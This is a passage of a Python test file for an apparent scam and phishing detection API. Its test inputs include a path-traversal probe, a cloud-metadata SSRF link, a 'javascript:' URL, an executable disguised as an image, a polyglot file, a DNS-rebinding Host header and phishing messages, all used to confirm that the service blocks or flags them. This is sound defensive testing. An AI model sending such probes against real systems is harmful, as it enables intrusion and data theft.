    for path in ("/admin", "/debug", "/app/web/index.html", "/../app/main.py", "/bug_report.md", "/.env", "/index.html"):
        assert client.get(path).status_code == 404


def test_api_zero_retention_headers_on_every_response(client, prod_client, auth):
    responses = [client.get("/health"), client.get("/"), client.post("/check/link", json={"url": "https://example.com/", **STATIC}),
                 client.post("/check/link", json={}), client.get("/nope"), prod_client.post("/check/link", json={"url": "https://example.com/"}),
                 client.post("/check/message", json={"text": "hello there friend", "channel": "sms"})]
    for r in responses:
        assert r.headers["cache-control"] == "no-store", r.request.url
        assert r.headers["pragma"] == "no-cache"
        assert r.headers["x-content-type-options"] == "nosniff" and r.headers["x-frame-options"] == "DENY"
        assert r.headers["referrer-policy"] == "no-referrer"
    assert "default-src 'none'" in prod_client.get("/health").headers["content-security-policy"]


def test_api_check_link_and_alias_agree(client):
    body = {"url": "https://trusted.example/redirect?url=https://evil.example.org/login", **STATIC}
    a, b = client.post("/check/link", json=body), client.post("/api/scan/url", json=body)
    assert a.status_code == b.status_code == 200
    ja, jb = a.json(), b.json()
    assert {"input_url", "normalized_url", "final_url", "risk", "triage", "domain"} <= set(ja)
    assert "NESTED_REDIRECT_URL" in {f["code"] for f in ja["risk"]["flags"]}
    assert ja["risk"] == jb["risk"] and ja["triage"] == jb["triage"]
    assert ja["triage"]["scam_category"] == triage.REDIRECT


def test_api_nested_ssrf_and_benign_links(client):
    r = client.post("/check/link", json={"url": "https://example.com/x?url=http://169.254.169.254/", **STATIC}).json()
    assert r["triage"]["scam_category"] == triage.INTERNAL and "INTERNAL_ADDRESS" in {f["code"] for f in r["risk"]["flags"]}
    ok = client.post("/check/link", json={"url": "https://example.com/login?next=/dashboard", **STATIC}).json()
    assert ok["triage"]["scam_category"] == triage.SAFE and ok["risk"]["risk_level"] == "low"


def test_api_media_raw_body_and_multipart(client):
    raw = client.post("/check/media", content=make_png(), headers={"Content-Type": "image/png", "X-Filename": "cat.png"})
    assert raw.status_code == 200 and raw.json()["risk"]["risk_level"] == "low" and raw.json()["filename"] == "cat.png"
    fake = client.post("/check/media", files={"file": ("holiday.jpg", EXE, "image/jpeg")})
    body = fake.json()
    assert fake.status_code == 200 and body["triage"]["scam_category"] == triage.MALWARE and body["triage"]["risk_level"] in ("high", "critical")
    assert body["forensics"]["detected_type"] == "exe"
    appended = client.post("/check/media", content=make_png() + ZIP, headers={"Content-Type": "image/png", "X-Filename": "a.png"}).json()
    assert "POLYGLOT_APPENDED_PAYLOAD" in {f["code"] for f in appended["risk"]["flags"]}


def test_api_media_limits_and_errors(client):
    assert client.post("/check/media", content=b"", headers={"Content-Type": "image/png"}).status_code == 400
    assert client.post("/check/media", files={"other": ("a.png", b"x", "image/png")}).status_code == 422
    big = b"0" * (5 * 1024 * 1024 + 70 * 1024)
    assert client.post("/check/media", content=big, headers={"Content-Type": "application/octet-stream"}).status_code == 413


def test_api_media_png_with_upi_qr(client):
    cv2 = pytest.importorskip("cv2")
    if not hasattr(cv2, "QRCodeEncoder"):
        pytest.skip("this OpenCV build cannot encode QR codes")
    qr = cv2.QRCodeEncoder.create().encode("upi://pay?pa=refund@oksbl&pn=Refund&am=2000&tn=cashback")
    qr = cv2.copyMakeBorder(cv2.resize(qr, None, fx=6, fy=6, interpolation=cv2.INTER_NEAREST), 40, 40, 40, 40, cv2.BORDER_CONSTANT, value=255)
    r = client.post("/check/media", content=cv2.imencode(".png", qr)[1].tobytes(), headers={"Content-Type": "image/png", "X-Filename": "qr.png"})
    assert r.json()["triage"]["scam_category"] == triage.UPI_TRAP and r.json()["qr_count"] == 1


def test_api_check_message(client):
    r = client.post("/check/message", json={"text": KYC_SMS, "channel": "sms"})
    body = r.json()
    assert r.status_code == 200 and body["links"][0]["url"] == "http://sbi-kyc-update.xyz/login"
    assert body["triage"]["risk_level"] in ("high", "critical") and body["triage"]["scam_category"] == triage.OTP_PHISH
    assert body["highlights"] and {"links", "tactics", "phone_numbers", "risk", "triage"} <= set(body)


def test_api_check_message_validation(client):
    assert client.post("/check/message", json={"text": "hello there", "channel": "fax"}).status_code == 422
    assert client.post("/check/message", json={"text": "hi", "channel": "sms", "admin": True}).status_code == 422
    assert client.post("/check/message", json={"text": "x" * 20001}).status_code == 422
    assert client.post("/check/message", json={"text": "  "}).status_code == 422
    too_big = client.post("/check/message", content=b'{"text":"' + b"a" * 200_000 + b'"}', headers={"Content-Type": "application/json"})
    assert too_big.status_code == 413
    echoed = client.post("/check/message", json={"text": "hello there", "channel": "sms", "secretfield": 1}).text
    assert "secretfield" not in echoed


def test_api_rate_limit_returns_429_with_retry_after(make_client):
    c = make_client(rate_limit_per_minute=3)
    statuses = [c.post("/check/message", json={"text": "hello there friend"}).status_code for _ in range(5)]
    assert statuses[:3] == [200, 200, 200] and statuses[3:] == [429, 429]
    limited = c.post("/check/message", json={"text": "hello there friend"})
    assert int(limited.headers["retry-after"]) >= 1 and limited.headers["cache-control"] == "no-store"


def test_api_owner_status_fails_closed(make_client):
    assert make_client().get("/owner/status").status_code == 503                      # no owner token configured
    owner = make_client(owner_token=OWNER)
    assert owner.get("/owner/status").status_code == 401                              # header missing
    assert owner.get("/owner/status", headers={"X-Owner-Token": "wrong-token-0123456789"}).status_code == 403
    assert owner.get("/owner/status", headers={"X-Owner-Token": OWNER[:-1]}).status_code == 403
    ok = owner.get("/owner/status", headers={"X-Owner-Token": OWNER})
    body = ok.json()
    assert ok.status_code == 200 and body["zero_retention"] is True and body["status"] == "ok"
    assert OWNER not in ok.text and "owner_token" not in ok.text and "api_key" not in ok.text.lower().replace("api_key_required", "")


def test_api_owner_status_leaks_no_secrets_in_production(make_client):
    c = make_client(env="production", api_key="k" * 24, owner_token=OWNER)
    ok = c.get("/owner/status", headers={"X-Owner-Token": OWNER})
    assert ok.status_code == 200 and "k" * 24 not in ok.text and OWNER not in ok.text
    assert ok.json()["env"] == "production" and ok.json()["api_key_required"] is True
    assert c.get("/docs").status_code == 404 and c.get("/openapi.json").status_code == 404


def test_api_owner_is_rate_limited_and_local_only(make_client):
    from fastapi.testclient import TestClient
    from app.main import create_app
    from app.security import Settings
    c = make_client(owner_token=OWNER, owner_rate_limit_per_minute=3)
    codes_seen = [c.get("/owner/status", headers={"X-Owner-Token": "bad-guess-0123456789"}).status_code for _ in range(5)]
    assert codes_seen[:3] == [403, 403, 403] and codes_seen[3:] == [429, 429]
    remote = TestClient(create_app(Settings(owner_token=OWNER)), client=("198.51.100.4", 1), raise_server_exceptions=False)
    assert remote.get("/owner/status", headers={"X-Owner-Token": OWNER}).status_code == 403


def test_api_check_routes_need_the_api_key_in_production(prod_client, auth, make_client):
    body = {"url": "https://example.com/", **STATIC}
    assert prod_client.post("/check/link", json=body).status_code == 401
    assert prod_client.post("/check/link", json=body, headers=auth).status_code == 200
    assert prod_client.post("/check/message", json={"text": "hello friend"}).status_code == 401
    assert prod_client.post("/check/media", content=make_png(), headers={"Content-Type": "image/png"}).status_code == 401
    assert make_client(env="production").post("/check/link", json=body).status_code == 503        # no key: fail closed


def test_api_strict_cors_and_origin_rules(client):
    ext = "chrome-extension://" + "a" * 32
    pre = client.options("/check/link", headers={"Origin": ext, "Access-Control-Request-Method": "POST",
                                                  "Access-Control-Request-Headers": "content-type"})
    assert pre.status_code == 200 and pre.headers["access-control-allow-origin"] == ext
    assert "access-control-allow-credentials" not in pre.headers
    posted = client.post("/check/link", json={"url": "https://example.com/", **STATIC}, headers={"Origin": ext})
    assert posted.status_code == 200 and posted.headers["access-control-allow-origin"] == ext
    for evil in ("https://evil.example", "http://127.0.0.1:9999", "null", "chrome-extension://short", "http://testserver.evil.example"):
        r = client.post("/check/link", json={"url": "https://example.com/", **STATIC}, headers={"Origin": evil})
        assert r.status_code == 403 and "access-control-allow-origin" not in r.headers, evil
        assert client.options("/check/link", headers={"Origin": evil, "Access-Control-Request-Method": "POST"}).status_code == 403
    same = client.get("/health", headers={"Origin": "http://testserver"})
    assert same.status_code == 200


def test_api_explicit_cors_origins_are_honoured(make_client):
    c = make_client(cors_origins=("http://127.0.0.1:5173",))
    r = c.post("/check/link", json={"url": "https://example.com/", **STATIC}, headers={"Origin": "http://127.0.0.1:5173"})
    assert r.status_code == 200 and r.headers["access-control-allow-origin"] == "http://127.0.0.1:5173"


def test_api_dns_rebinding_host_header_is_refused_in_local_mode(client, make_client):
    assert client.get("/health", headers={"Host": "evil.example"}).status_code == 403
    assert client.get("/health", headers={"Host": "127.0.0.1:8000"}).status_code == 200
    assert client.get("/health", headers={"Host": "localhost:8000"}).status_code == 200
    assert make_client(env="production", api_key="k" * 24).get("/health", headers={"Host": "safelink.example"}).status_code == 200


def test_api_errors_and_logs_do_not_leak_query_secrets(client, caplog, monkeypatch):
    from app import forensics
    def boom(*a, **k):
        raise RuntimeError("failed for https://secret.example/path?token=TOPSECRETVALUE&otp=123456 X-API-Key: LEAK-0123456789-abcdef")
    monkeypatch.setattr(forensics, "scan_url", boom)
    with caplog.at_level(logging.INFO):
        r = client.post("/check/link", json={"url": "https://secret.example/path?token=TOPSECRETVALUE", **STATIC})
    assert r.status_code == 500 and "TOPSECRETVALUE" not in r.text
    assert "TOPSECRETVALUE" not in caplog.text and "123456" not in caplog.text and "LEAK-0123456789" not in caplog.text


def test_api_phase_1_to_3_endpoints_still_behave(client):
    assert client.get("/health").status_code == 200
    r = client.post("/api/scan/url", json={"url": "http://127.0.0.1/", "expand": True, "check_whois": False, "check_ssl": False})
    assert r.status_code == 200 and r.json()["triage"]["scam_category"] == triage.INTERNAL
    assert client.post("/api/scan/url", json={"url": "javascript:alert(1)", **STATIC}).status_code == 422
    assert client.post("/api/scan/qr", files={"file": ("x.png", b"not an image", "image/png")}).status_code == 422
    assert client.post("/api/scan/sandbox", json={"url": "https://example.com/"}).status_code == 404     # opt-in only
